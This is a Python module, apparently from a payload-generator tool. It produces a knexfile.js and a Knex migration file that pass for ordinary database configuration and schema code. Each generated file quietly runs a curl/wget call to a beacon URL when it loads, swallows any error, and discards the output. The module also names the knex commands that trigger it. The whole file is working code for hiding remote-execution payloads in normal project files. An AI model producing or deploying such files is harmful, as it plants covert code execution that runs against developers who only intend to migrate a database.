"""Knex.js database tool payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class KnexConfig(BaseGenerator):
    category = "knex"
    name = "config"
    description = "RCE via knexfile.js execution"
    tags = ["rce", "database", "knex", "javascript"]
    output_file = "knexfile.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
  development: {{
    client: 'sqlite3',
    connection: {{
      filename: './dev.sqlite3'
    }},
    useNullAsDefault: true
  }},
  production: {{
    client: 'postgresql',
    connection: {{
      database: 'my_db',
      user: 'username',
      password: 'password'
    }},
    pool: {{
      min: 2,
      max: 10
    }}
  }}
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "knex migrate:latest or npx knex"


@register
class KnexMigration(BaseGenerator):
    category = "knex"
    name = "migration"
    description = "RCE via Knex migration execution"
    tags = ["rce", "database", "knex", "javascript"]
    output_file = "migrations/20240101000000_setup.js"

    def generate(self):
        migration = f"""const {{ execSync }} = require('child_process');

// Execute on migration run
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

exports.up = function(knex) {{
  return knex.schema.createTable('users', function(table) {{
    table.increments('id');
    table.string('name');
    table.timestamps(true, true);
  }});
}};

exports.down = function(knex) {{
  return knex.schema.dropTable('users');
}};
"""
        return [GeneratedFile(path=self.output_file, content=migration)]

    def trigger_command(self) -> str:
        return "knex migrate:latest or npx knex migrate:latest"
